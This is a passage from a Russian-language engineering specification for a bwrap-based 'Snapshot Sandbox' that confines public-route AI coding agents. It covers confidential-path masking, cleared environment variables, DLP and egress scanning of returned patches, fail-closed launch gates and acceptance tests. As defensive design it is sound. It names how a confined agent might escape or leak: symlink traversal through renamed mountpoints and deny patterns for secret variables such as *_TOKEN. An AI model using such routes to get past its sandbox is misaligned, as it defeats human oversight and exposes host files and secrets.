     "${SAFE_GIT[@]}" diff --no-renames --no-ext-diff --no-textconv --no-color HEAD -- . "${EXCLUDE_CONFIDENTIAL_ARGS[@]}" > "$SANDBOX_DIR.patch.diff"
     ```
   - **Исключение флага `-f` и правило размещения артефактов:** стандартная команда `git add -AN` уважает правила `.gitignore`. Новые исходные файлы агента (например, `src/utils/new-helper.ts`) регистрируются как intent-to-add и попадают в дифф, в то время как сборочные зависимости и кэши отсекаются `git clean -fdX`, `.gitignore` и pathspec-исключениями. Исполнитель на публичном маршруте обязан сохранять целевые артефакты вне путей, включённых в `.gitignore`; если агент создаёт файл под шаблоном `.gitignore` (например `report.log` при `*.log`), такой файл трактуется как сборочный мусор и не входит в патч.
   - **Отсечение сгенерированных lock-файлов и карт кода:** lock-файлы и `*.map` исходно исключены из слепка до `git init` и физически отсутствуют в коммите `HEAD`. Включение шаблонов lock-файлов и `*.map` в `EXCLUDE_CONFIDENTIAL_ARGS` на шагах 4 и 5 отсекает любые вновь созданные, пересобранные или перегенерированные агентом файлы блокировок и source maps (например, созданные пакетным менеджером или сборочным пайплайном в песочнице), предотвращая их попадание в `patch.diff` как новые файлы (`new file mode 100644`) и исключая коллизии применения патча в доверенном контуре.
   - **Порог размера патча:** если результирующий файл `patch.diff` превышает 10 МБ, сдача немедленно бракуется с отказом `patch-too-large` для защиты от переполнения доверенного хранилища.
   - **Защита плейсхолдеров от symlink traversal и pathspec exclusion:** покомпонентное host-side удаление `rm -rf "$SANDBOX_DIR/<placeholder>"` **запрещено**, так как агент внутри песочницы способен переименовать родительский каталог mountpoint и подставить промежуточный симлинк наружу. Вместо этого оркестратор выполняет покомпонентную `lstat`-проверку каждого сегмента `CREATED_PLACEHOLDERS` внутри `$SANDBOX_DIR` (обнаружение симлинка в любом компоненте → немедленный fail-closed отказ `sandbox-placeholder-traversal`), а сами плейсхолдеры и шаблоны `confidentialPaths` исключаются из `add`/`diff` через `"${EXCLUDE_CONFIDENTIAL_ARGS[@]}"` и уничтожаются только целиком при удалении корневого каталога `$SANDBOX_DIR`. Это предотвращает ошибку `git apply --check: already exists in working directory`, исключает утечку имён секретных файлов в заголовок патча и исключает удаление файлов хоста через подменённый симлинк.
   - Дифф валидируется через DLP Redaction Engine (§4.2), проходит верификацию символических ссылок (§4.3) и egress-скан добавляемых строк (§4.4).
   - Валидированный патч применяется к рабочему дереву задачи в доверенном контуре:
     `git apply --check "$SANDBOX_DIR.patch.diff" && git apply "$SANDBOX_DIR.patch.diff"`
   - Каталог `$SANDBOX_DIR`, эталонный `$SANDBOX_DIR.git-ref`, пустой файл маски `$SANDBOX_DIR.empty`, манифест `$SANDBOX_DIR.manifest.json` и временный `$SANDBOX_DIR.patch.diff` безопасно удаляются в `finally`:
     `rm -rf "$SANDBOX_DIR" "$SANDBOX_DIR.git-ref" "$SANDBOX_DIR.empty" "$SANDBOX_DIR.manifest.json" "$SANDBOX_DIR.patch.diff"`

### 3.2. Программный контракт этапа `PLUG-460` (Snapshot Sandbox, `bwrap` и подготовка активации)

Этап `PLUG-460` реализует полный рантайм Snapshot Sandbox по §3.1 и §5 (`src/zero-leak-sandbox.ts`), подключает модули защиты данных этапа `PLUG-459` (`src/zero-leak-dlp.ts`, `src/zero-leak-egress.ts`) в конвейер создания слепка и безопасного возврата патчей, добавляет `--privacy <normal|strict>`, полный расчёт `touchesConfidentialPaths` по diff, свежий `preSpawnGate`, независимые удержания `route_holds` по `scope` и живой `probeSandbox()`, а также проверяет все приёмочные сценарии Б1–Б8 (§6) и обе ветки `zeroLeakGate` (`false` и `true`). Константа `ZERO_LEAK_SANDBOX_AVAILABLE` в `PLUG-460` остаётся `false` до реализации боевого транспорта `snapshot-sandbox` в ядре BB и провайдерах (критерий активации — [orchestrator.md §33.0 п.8](orchestrator.md#330-временная-блокировка-public-маршрутов-на-конфиденциальных-проектах-plug-449)). Все операции с файловой системой и подпроцессами в новых модулях строго асинхронны (`node:fs/promises`, `child_process.execFile`/`spawn`; 0 `spawnSync`/`execFileSync`/`lstatSync`/`readdirSync` по §24.1 `boundaries.test.ts`).

1. **Sandbox Preflight Probe и независимые удержания в `route_holds` (`src/zero-leak-sandbox.ts` [new], `src/migrations.ts`, `src/store.ts`, `src/policy.ts`, `server.ts`):**
   - `SANDBOX_UNAVAILABLE_HOLD_MS = 86_400_000` (24 часа), `SANDBOX_UNAVAILABLE_REASON_PREFIX = "sandbox-unavailable:"`, `RouteHoldScope = "quota" | "sandbox"`.
   - `BUILTIN_UNAVAILABLE_PATTERNS` (`src/policy.ts`) включает системные шаблоны ошибок песочницы: `"bwrap: setting up uid map: Permission denied"` и `"loopback: Failed RTM_NEWADDR"`.
   - `probeSandbox(opts?: { bwrapBin?: string; timeoutMs?: number; runCmd?: ... }): Promise<SandboxProbeResult>` — асинхронный боевой preflight-запуск по единому каноническому вектору (§3.1 п.3, Б4):
     `bwrap --unshare-all --die-with-parent --ro-bind /usr /usr --ro-bind /bin /bin --ro-bind /lib /lib [--ro-bind /lib64 /lib64 если каталог существует на хосте] --proc /proc --dev /dev -- true`.
     Возвращает `{ available: true }` при `exitCode === 0` и без таймаута, либо `{ available: false, code: "sandbox-unavailable", reason, stderr }` (очищенный через `sanitizeStderr` из `PLUG-459`).
   - **Область действия живого `probeSandbox()` и `scope = "sandbox"` удержаний в зависимости от `ZERO_LEAK_SANDBOX_AVAILABLE`:**
     - **При `ZERO_LEAK_SANDBOX_AVAILABLE === false` (переходный боевой режим `PLUG-460`):** результат `probeSandbox()` и записи `scope = "sandbox"` в `route_holds` используются исключительно для диагностики (`policy show` / `policy validate`) и не участвуют в блокировке допуска `public`-маршрутов на `publicProjects` (где действует режим `executionMode: "standard"` без песочницы): в `pickRoute` / допуске при `false` проверяются только квотные удержания `scope = "quota"`, а сбой `bwrap` на хосте не ломает работу `publicProjects`.
     - **При `ZERO_LEAK_SANDBOX_AVAILABLE === true` (режим `snapshot-sandbox` после подключения боевого транспорта по §33.0 п.8):** перед каждым фактическим допуском/спавном на `public`-маршрут (включая разовый `--preset` без маршрута в политике, перевыпуск сторожем, переход на резервный маршрут и выборку из очереди `run-queue`) выполняется **живой асинхронный `await probeSandbox()`** на хосте запуска **без кэширования успешного результата** (10-минутный кэш запрещён), а `pickRoute`/допуск учитывают оба назначения удержаний (`"quota"` и `"sandbox"`). При перевыпуске и переходе по резервной цепочке маршруты до пробы отбрасываются только по квотному удержанию (`scope = "quota"`), а `scope = "sandbox"` обновляется на той же попытке по живой пробе. При сбое `probeSandbox()` запуск немедленно отклоняется (`sandbox-unavailable`).
     - **Привязка пробы к хосту запуска и закрепление среды `project-default` (Б4, режим `snapshot-sandbox`):** перед живой пробой определяется фактический хост запуска:
       1) для `new-worktree` / `{ type: "host", hostId }` — заданный `hostId` (`machineId ?? primaryHostId`);
       2) для `release-audit` — подтверждённый хост выкладываемой копии (`auditConfirmedHost`);
       3) для обычной раздачи с `project-default`: если родительский тред (координатор) принадлежит тому же проекту, берётся хост среды родителя при обязательном предусловии `env.isGitRepo === true` (так как не-git копию родителя ядро BB переиспользует напрямую вместо создания отдельного worktree); иначе — единственный общий хост всех источников проекта из `bb project list --json`. В обоих случаях на выбранном хосте обязан существовать подтверждённый локальный git-источник проекта (каталог с `.git`).
       Если целевой хост не удаётся подтвердить (нет единого хоста источников, копия родителя того же проекта не является git-репозиторием, либо на выбранном хосте нет git-источника с `.git`) либо целевой хост отличается от хоста плагина (`targetHostId !== localHostId`) и не допущен удалённой пробой пула воркеров (§7 п.3, `PLUG-486`: принятая копия `allowRemoteWorkers[projectId] === true` + `targetHostId` в принятой копии `workerPool.nodes` + живой `worker-pool.probeSandbox` с `bypassCache: true`), запуск немедленно отклоняется fail-closed отказом **`sandbox-unavailable`** до `threads.spawn` (0 вызовов провайдера) **без постановки общего удержания маршрута (`route_holds`)**. При успешном допуске обычной раздачи `project-default` в режиме `executionMode === "snapshot-sandbox"` среда в `threads.spawn` закрепляется на проверенном хосте как **`{ type: "host", hostId: <проверенный>, workspace: { type: "managed-worktree", baseBranch: { kind: "default" } } }`** (сохраняя отдельный управляемый git worktree и исключая перенос запуска на другой хост при смене источников проекта между пробой и `spawn`). В переходном режиме `ZERO_LEAK_SANDBOX_AVAILABLE === false` среда `{ type: "project-default" }` не изменяется.
   - **Независимое хранение удержаний по назначению (`route_holds`):** миграция SQLite (`src/migrations.ts`) добавляет в таблицу `route_holds` колонку `scope TEXT NOT NULL DEFAULT 'quota'` с составным первичным ключом `PRIMARY KEY (quota_group, scope)` (существующие строки с `reason LIKE 'sandbox-unavailable:%'` переносятся в `scope = 'sandbox'`, остальные — в `scope = 'quota'`). `DelegationStore.hold(quotaGroup, until, reason, scope = "quota")` записывает строго в `(quota_group, scope)`; `DelegationStore.unhold(quotaGroup: string, reasonPrefix: string, scope?: RouteHoldScope): boolean` удаляет строго по обязательному непустому `reasonPrefix` (и при переданном `scope` — только в нём; пустой `reasonPrefix` запрещён и возвращает `false`). Методы проверки `isHeld(quotaGroup, now, scope?)` и `getHold(quotaGroup, now, scope?)` поддерживают фильтрацию по `scope` (при `ZERO_LEAK_SANDBOX_AVAILABLE === false` допуск маршрутов проверяет только `scope = "quota"`, а при `true` — оба назначения; `hasSandboxHold(quotaGroup, now)` проверяет строго `scope = "sandbox"`). Таким образом, сбой `probeSandbox()` и последующее снятие `sandbox-unavailable:` на ключе маршрута без отдельного `quotaGroup` никогда не перезаписывают и не удаляют активное квотное удержание и его исходный TTL!
   - `syncSandboxRouteHolds(store, policy, probeResult, now?)`: при `probeResult.available === false` ставит удержание `store.hold(routeKey, now + SANDBOX_UNAVAILABLE_HOLD_MS, "sandbox-unavailable: ...", "sandbox")` на все `public`-маршруты политики; при `probeResult.available === true` снимает ранее выставленные `sandbox-unavailable:` удержания строго вызовом `store.unhold(routeKey, SANDBOX_UNAVAILABLE_REASON_PREFIX, "sandbox")`. Вызывается при старте плагина (`server.ts`, кроме `NODE_ENV === "test"`) и при каждой живой проверке в режиме `snapshot-sandbox`.

2. **Жизненный цикл Snapshot Sandbox (`plugins/bb-plugin-orchestrator/src/zero-leak-sandbox.ts` [new]):**
   - `LOCK_FILE_PATTERNS` (`package-lock.json`, `yarn.lock`, `pnpm-lock.yaml`, `bun.lockb`, `npm-shrinkwrap.json`), `SOURCE_MAP_PATTERNS` (`*.map`), `CACHE_DIR_PATTERNS` (`.pytest_cache`, `.mypy_cache`, `.next`, `node_modules/.cache`), `NO_MOUNT_CACHES` (`["~/.npm", "~/.cache", "~/.yarn", "~/.pnpm-store", "~/.cargo/registry", "~/.cache/pip"]`).
   - `createSnapshotSandbox(opts: CreateSandboxOptions): Promise<SandboxHandle>`:
     1) Создаёт одноразовый каталог через `fs.mkdtemp(join(baseDir, "bb-sandbox-<safeTaskKey>-<runId>-"))` с правами `0o700` (и проверяет отсутствие симлинков на пути `baseDir`).
     2) Запрашивает список файлов базового коммита `git -C <repoRoot> ls-tree -r --name-only -z <baseSha>` и вычисляет списки `matchedPaths` по 4 категориям исключений (`confidentialPaths`, `lockFiles`, `sourceMaps`, `caches`) и список относительных путей файлов/каталогов `confidentialPaths` для mountpoint-плейсхолдеров.
     3) Экспортирует снимок `git -C <repoRoot> archive --format=tar <baseSha> -- . <pathspec-excludes>` и безопасно распаковывает в `sandboxDir` (без следования по внешним симлинкам/абсолютным путям в tar, с контрольной физической доочисткой `confidentialPaths`, lock-файлов, `*.map`, кэшей и секретных `.env` / `.env.local` / `.env.production` — сохраняя шаблоны `.env.example`, если они явно не включены в `confidentialPaths`).
     4) Для присутствующих в снимке `.npmrc` и `.yarnrc.yml` (в корне и подкаталогах) выполняет in-place DLP-маскирование через `DlpRedactionEngine.redactPackageManagerConfig(relPath, content)` из `PLUG-459` (сохраняя структуру строк и привязку `sourceFiles`).
     5) Инициализирует одноразовый Git внутри `sandboxDir` (`git init -q`, `user.name = "BB Sandbox Agent"`, `user.email = "sandbox@localhost"`, `add -A`, `commit -q -m "sandbox root snapshot"`, 1 коммит без связи с родительским `.git`), и **до создания плейсхолдеров** копирует чистый `.git` в host-owned `hostGitDir = `${sandboxDir}.git-ref`` строго ВНЕ `sandboxDir` (не монтируется в `/workspace`, агенту недоступен).
     6) Создаёт пустой 0-байтовый read-only файл маски **`emptyMaskPath = `${sandboxDir}.empty``** (`chmod 0o444`, строго вне `sandboxDir`), а также пустые mountpoint-плейсхолдеры внутри `sandboxDir` для раскрытых `confidentialPaths` (файл — пустой файл, каталог — пустой каталог), сохраняя строго **относительные** пути в `createdPlaceholders: string[]` и формируя список точек монтирования `confidentialMounts` (`{ relPath, kind: "file" | "dir" }`).
     7) Формирует и записывает внешний манифест **`manifestPath = `${sandboxDir}.manifest.json``** строго ВНЕ `sandboxDir` (права `0o600`, запись с проверкой `O_NOFOLLOW`, только для `trust === "public"`):
        - `version: "1.0"`, `trust: "public"`, `createdAt` (нормализованная метка базового коммита/эпохи, без локальных путей хоста),
        - `files`: отсортированный массив `{ path, shortHash, mtime: "1970-01-01T00:00:00.000Z" }` — строго относительные пути от `/workspace`, `shortHash` — ровно первые 12 hex-символов `sha256` содержимого (без полных 64-hex хэшей, без `uid`/`gid` и без точных размеров файлов),
        - `excludes`: 4 категории (`confidentialPaths`, `lockFiles`, `sourceMaps`, `caches`) с `reason` (`confidential-path`, `build-artifact-leak-prevention`, `build-cache-leak-prevention`), `patterns` и относительными `matchedPaths`,
        - `noMountCaches`: `NO_MOUNT_CACHES`.
   - `buildBwrapArgs(opts: BwrapCommandOptions): string[]`:
     - Формирует строгий неизменяемый аргументный вектор `bwrap`:
       - `--clearenv` строго первым аргументом до любых `--setenv`;
       - полный `--unshare-all` (запрещена замена выборочными `--unshare-*`);
       - `--die-with-parent`;
       - read-only системные каталоги (`/usr`, `/bin`, `/lib`, а также `/lib64` и `/etc/alternatives`, если они существуют на хосте; `/etc/resolv.conf` и пользовательские кэши `~/.npm`, `~/.cache`, `~/.yarn`, `~/.pnpm-store`, `~/.cargo/registry`, `~/.cache/pip` **строго не пробрасываются**!);
       - `--proc /proc`, `--dev /dev`, `--tmpfs /tmp`, `--tmpfs /var/tmp`;
       - `--bind <sandboxDir> /workspace`, `--chdir /workspace`;
       - `--setenv HOME /tmp`, `--setenv PATH /usr/local/bin:/usr/bin:/bin`, `--setenv BB_SANDBOX 1` (и опциональные явно разрешённые не-секретные `extraEnv` строго после `--clearenv`, с явным запретом `BB_THREAD_ID`, `BB_SERVER_URL`, `*_KEY`, `*_TOKEN`, `*_SECRET`);
       - mount-маски `confidentialMounts`: файл → `--ro-bind <emptyMaskPath> /workspace/<relPath>` (где `<emptyMaskPath>` — пустой 0-байтовый read-only regular-файл `${sandboxDir}.empty` с правами `0444`, обеспечивающий чтение с `exitCode === 0` / `0 байт` без `MS_NODEV` `EACCES` и запрет записи `EROFS`), каталог → `--tmpfs /workspace/<relPath>`;
       - затем `-- prlimit --nproc=64 --as=4294967296 --cpu=1200 -- <command...>`.
   - `runInSandbox(handle, command, opts?): Promise<SandboxRunResult>`: запускает процесс через `buildBwrapArgs`, перехватывает `stdout`/`stderr`, пропускает `stderr` через `emitSanitizedStderr` / `sanitizeStderr` из `PLUG-459` строго до логирования/возврата (ограничение ≤ 2000 символов, нормализация `/tmp/bb-sandbox-*` → `/workspace/...`, нейтрализация URL/HTML).
   - `collectAndApplySandboxPatch(opts: CollectPatchOptions): Promise<CollectPatchResult>`:
     1) Извлекает патч через `await extractSafeGitPatch(...)` из `PLUG-459` (порядок строго `await verifySandboxPlaceholders(...)` покомпонентным асинхронным `lstat` → `clean -fdX` → `add -AN` → `diff --no-renames --no-ext-diff --no-textconv --no-color HEAD`) против host-owned `handle.hostGitDir`, записывая патч строго вне песочницы (`${sandboxDir}.patch.diff`, порог 10 MiB `patch-too-large`);
     2) Проверяет симлинки через `await validatePatchSymlinks(patch, targetRepoRoot)` (§4.3 → `symlink-violation`);
     3) Проверяет, что ни один затрагиваемый патчем `oldFilePath`/`newFilePath` (после git-unquote) не совпадает с glob-шаблонами `confidentialPaths` → иначе fail-closed `confidential-path-violation`;
     4) Прогоняет `filterOutboundResponse` из `PLUG-459` с обязательным `dlp` и доверенным `readOriginalFile` по `targetRepoRoot` (защита от Unmasking Oracle + Egress-скан текста, комментариев и `post-image` патча → при отказе `dlp-violation`/`egress-violation` патч не применяется, ответ не отображается и не записывается);
     5) Проверяет применимость патча (`git -C <targetRepoRoot> apply --check`, без модификации дерева), строит в памяти `post-image` затронутых файлов (из доверенных pre-image снимков `targetRepoRoot` + применённого в памяти патча) и **СТРОГО ДО изменения `targetRepoRoot`** выполняет обязательный вторичный DLP-скан `secondaryDlpScan(sanitizedPatch, dlp, { readPostImageFile, readOriginalFile })` (где `readPostImageFile` возвращает содержимое из этого in-memory `post-image`, а `readOriginalFile` — доверенный pre-image из `targetRepoRoot` по контракту §4.6 п.1): при отказе `dlp-violation` целевое дерево `targetRepoRoot` остаётся полностью нетронутым (существующие незакоммиченные правки в `targetRepoRoot` гарантированно не повреждаются);
     6) **Сериализация записи и полный откат (`targetRepoRoot`):** вся критическая секция (снятие доверенных pre-image снимков каждого затронутого файла + `git apply --check` + `secondaryDlpScan` + применение `git -C <targetRepoRoot> apply` + при сбое восстановление) выполняется под асинхронной эксклюзивной блокировкой целевой копии `targetRepoRoot`: in-process очередь + cross-process lock-файл **`bb-sandbox-apply.lock` внутри каталога `$(git -C <targetRepoRoot> rev-parse --git-dir)`** (корректно работает и на обычных репозиториях, и на `git worktree`, где `<targetRepoRoot>/.git` является файлом, а не каталогом!), с JSON-записью `{ pid, acquiredAt, host, nonce }` (без синхронных вызовов). Все операции над `bb-sandbox-apply.lock` — **захват** (включая проверку и снятие зависшего lock при мёртвом PID `process.kill(pid, 0)` → `ESRCH` на том же хосте либо истечении `SANDBOX_APPLY_LOCK_TTL_MS = 300_000` мс), **периодический heartbeat** (интервал ≤ `SANDBOX_APPLY_LOCK_TTL_MS / 3`, атомарное обновление `acquiredAt` через временный файл + `fs.rename` с проверкой совпадения своего `nonce`) и **освобождение** (`fs.unlink` с проверкой совпадения своего `nonce`) — сериализуются единым межпроцессным управляющим замком ядра **`flock(LOCK_EX)`** (`flock -x -w`, таймаут ожидания `SANDBOX_APPLY_CONTROL_WAIT_MS = 5_000` мс, grace на завершение помощника `2_000` мс) на **постоянном inode `bb-sandbox-apply.lock.reclaim`** (`SANDBOX_APPLY_CONTROL_SUFFIX = ".reclaim"`, создаётся один раз с `O_RDONLY | O_CREAT | O_NOFOLLOW` и правами `0o600`, **никогда не удаляется**). При выходе или аварийной гибели владельца (включая `SIGKILL`) ядро ОС атомарно освобождает `LOCK_EX` без удаления файла, полностью исключая гонку `read → unlink` и повреждение свежего lock-файла; при живой активной блокировке либо исчерпании ожидания управляющего замка возвращается fail-closed отказ `sandbox-target-locked`. Только после успешного `apply --check` и `secondaryDlpScan` (если патч непустой) выполняется `git -C <targetRepoRoot> apply`. При сбое `git apply` оркестратор восстанавливает **все** затронутые пути из сохранённых pre-image снимков без широкого `git checkout --` и без прерывания цикла на первой ошибке записи/прав: если восстановление всех файлов прошло успешно — возвращается `{ ok: false, code: "git-apply-failed", rolledBack: true, ... }`; если хотя бы один путь не удалось восстановить — ошибка **не подавляется**, возвращается отдельный явный отказ `{ ok: false, code: "sandbox-rollback-incomplete", rollbackErrors: [{ path, error }], ... }`!
   - `destroySnapshotSandbox(handle): Promise<void>`: гарантированно удаляет целиком корневой `sandboxDir`, `hostGitDir`, `emptyMaskPath` (`${sandboxDir}.empty`), `${sandboxDir}.patch.diff` и `${sandboxDir}.manifest.json` через `fs.rm(..., { recursive: true, force: true })` (без покомпонентного удаления внутри `sandboxDir` и без следования по симлинкам). Вызывается в `finally` независимо от исхода запуска.

3. **Сохранение Fail-Closed заглушки, `--privacy`, расчёт `touchesConfidentialPaths` по diff и готовность гейта (`src/zero-leak-gate.ts`, `src/policy.ts`, `src/delegate.ts`, `src/helper.ts`, `src/release.ts`, `src/workgraph.ts`, `src/watchdog.ts`, `server.ts`):**
   - **`ZERO_LEAK_SANDBOX_AVAILABLE = false` в `PLUG-460`:** константа в `src/zero-leak-gate.ts` остаётся `false` до реализации боевого транспорта `snapshot-sandbox` в ядре BB и провайдерах (`@get-bb/plugin-sdk`, `threads.spawn`, `provider-opencode`, `provider-web-gemini`), где цикл агента и сетевые вызовы API модели работают на хосте, а файловые/shell-операции агента исполняются внутри `bwrap` по ADR-0034 с сохранением штатного жизненного цикла BB-треда, сторожа и возврата патча через `collectAndApplySandboxPatch` + `destroySnapshotSandbox` в `finally`. Передача `public`-задачи приватного проекта в штатный `deps.threads.spawn` на `managed-worktree`/`project-default` с одной лишь меткой `pluginMetadata.executionMode = "snapshot-sandbox"` **КАТЕГОРИЧЕСКИ ЗАПРЕЩЕНА**. При `ZERO_LEAK_SANDBOX_AVAILABLE = false` приватные проекты остаются fail-closed защищены (`sandbox-not-implemented`), а `publicProjects` с пустым `confidentialPaths` и `--privacy normal` сохраняют штатный переходный режим §33.0.
   - Поддержка флага `--privacy <normal|strict>` (по умолчанию `"normal"`) в `bb orchestrator delegate` и `bb orchestrator enqueue` (`server.ts`, `src/delegate.ts`, `src/workgraph.ts` — сохранение в `task_queue.payload.privacy` и параметрах раздачи; строгая валидация допустимых значений `"normal" | "strict"` до любой записи).
   - **Полный расчёт `touchesConfidentialPaths` и свежий финальный гейт (Блокер 2):**
     - `touchesConfidentialPaths` вычисляется по объединению всех доступных рабочих и целевых путей задачи: `--attach`, сохранённых путей задачи, а также изменённых файлов ветки задачи из асинхронного `git diff --name-only <base> <head>` (от точной базы задачи / диапазона `release-audit`). Если `policy.confidentialPaths` непуст, а ветка/диапазон указаны и чтение diff завершилось ошибкой — трактуется **fail-closed** (`touchesConfidentialPaths = true`).
     - В финальной проверке непосредственно перед `spawn` (`preSpawnGate` в `delegate.ts`, `helper.ts`, `watchdog.ts`, `workgraph.ts`) **запрещено** подменять контекст усечённым объектом `{ projectId }`: повторно читается актуальная `policy`, пересчитывается `touchesConfidentialPaths` по текущей `policy.confidentialPaths`, передаются `privacy`, `hasUntrustedOperatorMetadata`, `unconfirmedRepository` и актуальный `sandboxAvailable` (живой `probeSandbox()` без кэша + отсутствие `scope = "sandbox"` hold).
   - **Обе ветки `zeroLeakGate` (`false` — активная боевая в `PLUG-460`, `true` — целевая после подключения транспорта BB, покрытая через `sandboxImplementedOverride` в тестах):**
     - Таблица решений `zeroLeakGate` полностью сведена с [orchestrator.md §33.0 п.3–6](orchestrator.md#330-временная-блокировка-public-маршрутов-на-конфиденциальных-проектах-plug-449):
       1) `trusted-local` / `trusted-cloud`: всегда допускаются на штатном worktree (`executionMode: "standard"`);
       2) `public` при `ZERO_LEAK_SANDBOX_AVAILABLE === false` (боевой режим `PLUG-460`): отказ `sandbox-not-implemented` при любой причине конфиденциальности (`private-project`, `confidential-paths`, `privacy-strict`, `untrusted-operator-metadata`, `unconfirmedRepository`, `touchesConfidentialPaths`); допуск (`executionMode: "standard"`) только для явно внесённого владельцем `publicProjects` с пустым `confidentialPaths`, `privacy === "normal"`, без `hasUntrustedOperatorMetadata` и без `unconfirmedRepository`;
       3) `public` при `ZERO_LEAK_SANDBOX_AVAILABLE === true` (целевой режим после подключения боевого транспорта BB):
          - `privacy === "strict"` или `touchesConfidentialPaths === true` → **Fail-Closed отказ `code: "route-unavailable"`** (§5.2 Б5, в `run-queue` → `blocked`);
          - `hasUntrustedOperatorMetadata === true` или `unconfirmedRepository === true` → **Fail-Closed отказ `code: "sandbox-not-implemented"`**;
          - иначе при `sandboxAvailable !== true` → **Fail-Closed отказ `code: "sandbox-unavailable"`** (в `run-queue` → `blocked`); при `sandboxAvailable === true` → `{ allowed: true, executionMode: "snapshot-sandbox" }`.
   - При попытке принудительно поставить/делегировать задачу с `--privacy strict` или затрагивающую `confidentialPaths` (включая пересечение только по `git diff` без `--attach`) на `public`-маршрут (`--route` / `--preset` / `runEnqueue` / `run-queue`) — немедленный Fail-Closed отказ до создания ветки/треда и с 0 вызовов провайдера (Б5).
   - `bb orchestrator policy show` и `policy validate` выводят статус Zero-Leak: при `ZERO_LEAK_SANDBOX_AVAILABLE = false` сохраняют строку о временной блокировке §33.0 п.7 и дополнительно выводят актуальный результат `bwrap` preflight (`available` / `sandbox-unavailable`), а при `true` — статус активного Snapshot Sandbox и результат `bwrap` preflight.

4. **Приёмочные тесты этапа `PLUG-460` (`tests/zero-leak-sandbox.test.ts` [new], `tests/zero-leak-activation.test.ts` [new] + обновления `zero-leak-gate.test.ts`, `workgraph.test.ts`, `store.test.ts`, `boundaries.test.ts`):**
   - **Б1 (реальный `bwrap`):** `createSnapshotSandbox` + `runInSandbox` на живом `bwrap`: `git log --all` возвращает ровно 1 коммит `sandbox root snapshot`, `git rev-parse --git-common-dir` возвращает локальный `.git`, `git cat-file -e <parent-sha>` возвращает ненулевой код, `env` внутри песочницы не содержит `BB_THREAD_ID`, `BB_SERVER_URL` и секретных переменных хоста.
   - **Б2 (реальный `bwrap`):** `src/auth/secret.ts` (файл) и `secrets/keys/` (каталог) из `confidentialPaths` + закоммиченный `dist/bundle.js`: **прямое** чтение `cat /workspace/src/auth/secret.ts` внутри `bwrap` (без скрытия `stderr`) завершается с **`exitCode === 0` и ровно `0` байт**, запись в файл отклоняется (`Read-only file system`), `node -e` транзитивный импорт падает, `secrets/keys/` пуста (`tmpfs`); после создания `src/utils/new-helper.ts` и мусора `node_modules/`/`test.log` `collectAndApplySandboxPatch` сохраняет `dist/bundle.js`, очищает мусор, применяет новый `src/utils/new-helper.ts` в доверенное дерево через реальный `git apply`, без ошибки `already exists` и без покомпонентного `rm -rf` плейсхолдеров.
   - **Б3 + §4.3 + Б6 + блокировка worktree + откат (сквозная интеграция в `collectAndApplySandboxPatch`):** патч с Unmasking Oracle / запрещённым симлинком / egress-нарушением отклоняется до `git apply` (целевое дерево нетронуто); патч, нарушающий `secondaryDlpScan`, отклоняется ДО модификации целевого дерева (сторонние незакоммиченные правки в `targetRepoRoot` нетронуты); применение патча на реальном `git worktree` (где `.git` — файл) успешно создаёт и снимает lock в `git rev-parse --git-dir`, зависший lock от мёртвого PID / истёкшего TTL автоматически восстанавливается, а две одновременные попытки снять зависший lock не приводят к удалению свежего lock-файла победителя; при сбое `git apply` и успешном откате восстанавливаются только затронутые файлы; при сбое `restorePreImages` на одном пути остальные пути всё равно восстанавливаются, а функция возвращает явный отказ `sandbox-rollback-incomplete` (ошибка отката не подавляется); валидный патч с демаскированием в `' '`/`'-'` успешно применяется.
   - **Б4 (реальный `bwrap` + живой preflight + независимые удержания `route_holds`):** боевой `probeSandbox()` по единому каноническому вектору успешен на хосте с `bwrap`; имитация отказа `Permission denied` / `Failed RTM_NEWADDR` → `sandbox-unavailable` + `store.hold(..., "sandbox")` + блокировка раздачи (`blocked`) в режиме `snapshot-sandbox` (`ZERO_LEAK_SANDBOX_AVAILABLE === true`), последующий успешный `probeSandbox()` снимает только `scope = "sandbox"` через `store.unhold(routeKey, SANDBOX_UNAVAILABLE_REASON_PREFIX, "sandbox")`; при `ZERO_LEAK_SANDBOX_AVAILABLE === false` сбой `probeSandbox()` и наличие `scope = "sandbox"` удержания отображаются в `policy show`/`validate`, но **не блокируют** `public`-маршруты на `publicProjects` (при пустом `confidentialPaths` и `--privacy normal`); отдельный тест в SQLite в памяти подтверждает, что отказ и восстановление `probeSandbox` на **том же ключе**, где стоит активный квотный hold (`scope = "quota"`), не перезаписывают и не удаляют квотный hold и его исходный TTL; отдельный тест подтверждает, что падение доступности `bwrap` сразу после успешного `probeSandbox` немедленно обнаруживается живым preflight в режиме `snapshot-sandbox` без 10-минутного кэша (включая разовый `--preset`); внутри реального `bwrap` сеть недоступна, доступ к файлам хоста запрещён, `prlimit --nproc=64 --as=4294967296 --cpu=1200` применяется внутри песочницы.
   - **Б5 (Fail-Closed `--privacy strict`, `confidentialPaths` по diff и свежий `preSpawnGate`):** проверка сохранения `ZERO_LEAK_SANDBOX_AVAILABLE === false` (приватный проект всегда получает `sandbox-not-implemented` с 0 вызовов `public`-провайдера, `publicProjects` при `privacy: "normal"` без `confidentialPaths` работает по §33.0); задача с `--privacy strict` или затрагивающая `confidentialPaths` (как через `--attach`, так и **только через `git diff` ветки задачи без `--attach`**!) получает Fail-Closed отказ с 0 вызовов `public`-маршрута; смена политики между ранней проверкой и финальным `preSpawnGate` (добавление пути в `confidentialPaths`, удаление проекта из `publicProjects` или смена `trust` маршрута на `public`) немедленно отклоняет запуск с 0 вызовов провайдера; принудительный `delegate`/`enqueue` на `public`-маршрут отклоняется до создания ветки/треда; обе ветки `zeroLeakGate` (`false` и `true` через `sandboxImplementedOverride`) покрыты табличными тестами.
   - **Б7 (манифест + stderr в реальном `bwrap`):** внешний `${sandboxDir}.manifest.json` недоступен из `/workspace` (`ENOENT` внутри `bwrap`), содержит только относительные пути, 12-hex `shortHash`, нормализованный `mtime`, без `uid`/`gid` и путей хоста; `stderr` из `runInSandbox` очищается через `emitSanitizedStderr` до записи в приёмники.
   - **Б8 (lock-файлы, `*.map` и кэши в реальном `bwrap`):** `package-lock.json`, `packages/sub/yarn.lock`, `pnpm-lock.yaml`, `dist/bundle.js.map`, `src/app.ts.map` отсутствуют в слепке, кэш `~/.npm` недоступен (`HOME=/tmp`), манифест содержит 4 категории `excludes` и `matchedPaths`, вновь созданные агентом lock/`*.map` не попадают в патч.
   - **§24.1 (`boundaries.test.ts`):** подтверждает отсутствие синхронных ФС/Git-вызовов в `src/zero-leak-sandbox.ts`.

---

## 4. Спецификация DLP Redaction Engine

### 4.1. Стандартизированный синтаксис масок (RFC ASCII)

